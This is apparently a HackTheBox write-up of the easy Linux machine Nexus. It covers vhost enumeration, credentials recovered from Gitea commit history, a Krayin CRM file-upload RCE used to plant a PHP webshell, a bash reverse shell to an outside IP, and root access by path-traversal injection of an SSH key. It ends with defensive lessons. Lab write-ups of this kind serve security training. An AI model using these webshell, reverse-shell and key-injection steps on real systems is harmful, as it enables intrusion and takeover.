# **Nexus - HackTheBox Writeup**

| **Detail** | **Info** |
| --- | --- |
| Machine | Nexus |
| OS | Linux (Ubuntu) |
| Difficulty | Easy |
| Date Solved | 7 August 2026 |
| Link | [HTB-Nexus](https://www.hackthebox.com/machines/nexus) |

## Executive Summary
Nexus is an easy-rated Linux machine, hosting a government-themed website about energy usage. It has two hidden subdomains, a Gitea repository and Krayin dashboard, discovered through virtual host enumeration. A ```.env``` file is present in the repository. It has a commit history that exposes a deleted credential. The credentials are reused on the Krayin dashboard, which has a version vulnerable to **CVE-2026-38526**. Exploitation delivers a webshell as ```www-data```. Upon exploring the dashboard, another ```.env``` file is present with credentials to SSH for user ```jones```. **User flag** is retrieved by logging in as ```jones``` and further privilege escalation to ```root``` by abusing a root-owned systemd timer. The script uses Python's ```os.path.join()``` without path sanitization, allowing a Git path traversal attack to write a SSH public key directly into ```/root/.ssh/authorized_keys```. Root access is enabled without password and **root flag** is retrieved from there.

## Tools Used
- **nmap** - Network exploration and port scanning.
- **ffuf** - Subdomain enumeration.
- **Gitea** - Source code inspection and credential extraction.

## Reconnaissance
Initial recon using nmap to fully scan active ports with service and OS detection on the machine.
```bash
┌──(root㉿kali)-[/home/kali]
└─# nmap -p- -sV -O -T4 10.129.21.238
```

```bash
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.16 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    nginx 1.24.0 (Ubuntu)
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.19
```

The scan shows two ports open. Those ports are for SSH(22) and HTTP(80).

Since nginx uses virtual host routing, to open the web app, the hostname must be mapped locally first in ```/etc/hosts```.

The website reveals a government website about programmes made by the Department of Energy & Climate. 
![Nexus Website](images/1.png)

The website doesn't have much attack surface, however I found a job application at the bottom of the page. The buttons do nothing other than lead to email. Two emails are noted there ```j.matthew@nexus.htb``` and ```careers@nexus.htb```, it is good to keep them in mind.
![Nexus Website Job Application](images/2.png)

Tried to send email to both addresses ```j.matthew@nexus.htb``` and ```careers@nexus.htb``` with *Operations Specialist – Customer Platforms* as the subject line, hoping they might respond with something when triggered. However, email DNS not found.

## Enumeration
### Directory Scanning
Used ```ffuf``` to do a directory scan on the URL, which revealed no results other than its ```index.html```.

```bash
ffuf -u http://nexus.htb/FUZZ -w /usr/share/wordlists/dirb/common.txt
```

```bash
index.html              [Status: 200, Size: 49296, Words: 16653, Lines: 1268, Duration: 64ms]
```

### Subdomain Scanning
Used ```ffuf``` again to do a subdomain enumeration now. The default response size for non-existent subdomains was 154. I exclude those false positives from the scan.

```bash
ffuf -u http://nexus.htb -H "Host: FUZZ.nexus.htb" -w /usr/share/wordlists/dirb/common.txt
```

```bash
...
zope                    [Status: 302, Size: 154, Words: 4, Lines: 8, Duration: 51ms]
zip                     [Status: 302, Size: 154, Words: 4, Lines: 8, Duration: 55ms]
zips                    [Status: 302, Size: 154, Words: 4, Lines: 8, Duration: 53ms]
zimbra                  [Status: 302, Size: 154, Words: 4, Lines: 8, Duration: 54ms]
zoom                    [Status: 302, Size: 154, Words: 4, Lines: 8, Duration: 57ms]
zt                      [Status: 302, Size: 154, Words: 4, Lines: 8, Duration: 56ms]
```

Retry ```ffuf``` for subdomain enumeration, but exclude the false positives by their sizes this time.

```bash
ffuf -u http://nexus.htb -H "Host: FUZZ.nexus.htb" -w /usr/share/wordlists/dirb/common.txt -fs 154
```

Discovered two subdomains which are ```billing``` and ```git```.

```bash
billing                 [Status: 302, Size: 390, Words: 60, Lines: 12, Duration: 122ms]
git                     [Status: 200, Size: 14472, Words: 1195, Lines: 242, Duration: 53ms]
```

Before those subdomains can be opened, they have to be mapped out as well in ```/etc/hosts```.

```billing.nexus.htb``` shows a login page and is powered by Krayin CRM.
![billing.nexus.htb](images/3.png)

```git.nexus.htb``` shows a Gitea instance, a self-hosted Git repository.
![git.nexus.htb](images/4.png)

The Gitea repository has an uploaded ```.env``` file with no password for the database.
![Repository git.nexus.htb](images/5.png)

Upon further inspection, the commit history shows the password before it was deleted. Thus, completing the credential information that is needed.
![Commit history crdentials](images/6.png)

### Logging in Krayin CRM
For the login credential, used ```j.matthew@nexus.htb``` as username with the previously found password.
![Krayin Dashboard](images/7.png)

Found the Krayin version, which made it possible for to search up a CVE related to it. An authenticated RCE vulnerability in Krayin CRM is found listed as **CVE-2026-38526**.
![Krayin version](images/8.png)

## Exploitation
**CVE-2026-38526** is a vulnerability caused by TineMCE media upload endpoint performns no server-side validation on uploaded file types. An authenticated user can upload a PHP file with an ```image/jpeg``` MIME type without having its actual content inspected by the server. Uploaded files are stored in a web-accessible directory ```/storage/tinymce/```, where a GET request to the uploaded file causes PHP to execute it.

Create a webshell:
```bash
echo '<?php system($_GET["cmd"]); ?>' > shell.php
```

Then, run the exploit script to upload it.
```bash
python3 exploit.py -t http://billing.nexus.htb -u j.matthew@nexus.htb -p 'N27xh!!2ucY04' -f shell.php
```

```bash
[+] File uploaded successfully.
Path to file: http://billing.nexus.htb/storage/tinymce/533fe40a8dd8168c0d05b9b14fe99e15.php
```

Executing ```whoami``` to confirm the webshell is in.
```bash
curl "http://billing.nexus.htb/storage/tinymce/533fe40a8dd8168c0d05b9b14fe99e15.php?cmd=whoami"
```

It responds with ```www-data```, indicating that the RCE is successful.

Time to spawn in a shell to gain access.

Set up a listener first.
```bash
nc -lvnp 4444
```

And call the webshell in another terminal.
```bash
curl "http://billing.nexus.htb/storage/tinymce/533fe40a8dd8168c0d05b9b14fe99e15.php?cmd=bash+-c+'bash+-i+>%26+/dev/tcp/10.10.16.133/4444+0>%261'"
```

Gained access and upgraded my shell.
```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

Traversed the directories and came accross the ```.env``` file, which contains plaintext database credentials.
```
...
DB_CONNECTION=mysql
DB_HOST=127.0.0.1
DB_PORT=3306
DB_DATABASE=krayin
DB_USERNAME=krayin
DB_PASSWORD=y27xb3ha!!74GbR
DB_PREFIX=
...
```

Read ```/etc/passwd``` file. I am looking for users with interactive shell access (```/bin/bash```):
```bash
root:x:0:0:root:/root:/bin/bash
jones:x:1000:1000:,,,:/home/jones:/bin/bash
git:x:111:112:Git Version Control,,,:/home/git:/bin/bash
```

Tried to login SSH using user ```root``` with the password ```y27xb3ha!!74GbR```, but it was denied. Then, attempted again using user ```jones``` with the same password and succeeded.
```bash
ssh jones@nexus.htb
```

```bash
total 28
drwxr-x--- 3 jones jones 4096 May 12 12:26 .
drwxr-xr-x 4 root  root  4096 May 12 12:06 ..
lrwxrwxrwx 1 root  root     9 May 12 12:26 .bash_history -> /dev/null
-rw-r--r-- 1 jones jones  220 Mar 23 10:45 .bash_logout
-rw-r--r-- 1 jones jones 3771 Mar 23 10:45 .bashrc
drwx------ 2 jones jones 4096 May 12 12:06 .cache
-rw-r--r-- 1 jones jones  807 Mar 23 10:45 .profile
-rw-r----- 1 root  jones   33 Aug  6 04:34 user.txt
```

Retrieved the **user flag**.
![User Flag](images/9.png)

## Privilege Escalation
Checked what services are scheduled to run in the system.
```bash
systemctl list-timers --no-pager --full
```

```bash
NEXT                            LEFT LAST                              PASSED UNIT                           ACTIVATES
Fri 2026-08-07 02:14:54 UTC      35s Fri 2026-08-07 02:13:54 UTC      24s ago gitea-template-sync.timer      gitea-template-sync.service
Fri 2026-08-07 02:20:00 UTC     5min Fri 2026-08-07 02:10:00 UTC 4min 18s ago sysstat-collect.timer          sysstat-collect.service
Fri 2026-08-07 02:30:08 UTC    15min Fri 2026-08-07 01:43:46 UTC    30min ago fwupd-refresh.timer            fwupd-refresh.service
...
```

Found ```gitea-template-sync.timer``` is scheduled to fire off every minute, unlike other services.

### Vulnerable Code Analysis
Read the content of the unit, found a vulnerability. It clones all Gitea repositories marked as templates and copies their files to ```/home/git/template-staging/<owner>/<repo/>```.

The critical vulnerability is in how it constructs the destination file path:
```python
...
    # Extract files to staging directory
    for mode, objhash, filepath in entries:
        target = os.path.join(stage_path, filepath)
        target_dir = os.path.dirname(target)

        try:
            os.makedirs(target_dir, exist_ok=True)
            GIT = ['git', '-c', 'safe.directory=*']
            cat_result = subprocess.run(
                GIT + ['cat-file', 'blob', objhash],
                cwd=bare_path,
                capture_output=True, timeout=10
            )
            if cat_result.returncode != 0:
                continue

            with open(target, 'wb') as f:
                f.write(cat_result.stdout)
...
```

The code matches a CWE-22 vulnerability. Normally, Git prevents ```../``` in file paths through its ```verify_path()``` check. However, by writing raw git objects directly to ```.git/objects/```, it bypassed the check.

In addition, Python's ```os.path.join()``` does not sanitize directory traversal, making it dangerous when used with untrusted input without prior validation.

### SSH Key Injection
Generated an SSH key for my local machine.
```bash
ssh-keygen -t ed25519 -f /tmp/.k -N ''
```

After generation, the aim is for the public key to be stored by the vulnerable code to template repository on Gitea.

Logged in to ```git.nexus.htb``` using ```jones``` credentials.
![Logged in Gitea](images/10.png)

As ```jones```, created a new template repository named ```test```.
![Create Repository](images/11.png)

Clone the repository on the target box.
```bash
cd /tmp
git clone http://jones:'y27xb3ha!!74GbR'@localhost:3000/jones/test.git
cd test
```

Create malicious git object for the directory traversal payload. [build.py](scripts/build.py) creates a raw git tree object with ```../../../../../root/.ssh/authorized_keys``` as the file path, bypassing Git's ```verify_path()``` check entierely by writing directly to ```.git/objects/```
```bash
python3 /tmp/build.py
```

```
Done: ba93bd8d27e5f0f3b870279536a9b2bef392c4fd
```

Force push the malicious commit to Gitea.
```bash
git push -u origin main --force
```

Using this command to monitor, whether the code has been synced.
```bash
cat /var/log/template-sync.log
```

```
[2026-08-07 03:35:58] Template sync starting
[2026-08-07 03:35:59] Found 1 template repo(s)
[2026-08-07 03:35:59] Syncing template: jones/test
[2026-08-07 03:35:59]   ls-tree failed: fatal: Not a valid object name HEAD
[2026-08-07 03:35:59] Template sync complete
```

Transfer the public key to my local machine.
```bash
scp jones@nexus.htb:/tmp/.k /tmp/.k
chmod 600 /tmp/.k
```

Log in SSH as ```root```.
```bash
ssh -i /tmp/.k root@nexus.htb
```

Retrieved the **root flag**.
![Root Flag](images/12.png)

## Lessons Learned
1. **Never** upload or leak credentials in a version control repository, since it will be recorded in its commit history. If leak happens, immediately rotate credentials.
2. Use ```.gitignore``` to prevent uploading unwanted files like ```.env```.
3. Update tech stack to latest versions when possible, especially when a CVE is found on the current version.
4. Avoid reusing credentials for multiple different logins.
5. ```os.path.join()``` does not sanitize path traversal. Always validate and normalize paths with ```os.path.normpath()``` and verify the resolved path stays within the intended directory before writing.

## References
- [CVE-2026-38526 - Krayin CRM Authenticated RCE](https://www.cve.org/CVERecord?id=CVE-2026-38526)
- [Exploit for CVE-2026-38526](https://www.exploit-db.com/raw/52629)
- [CWE-22 - Path Traversal](https://cwe.mitre.org/data/definitions/22.html)
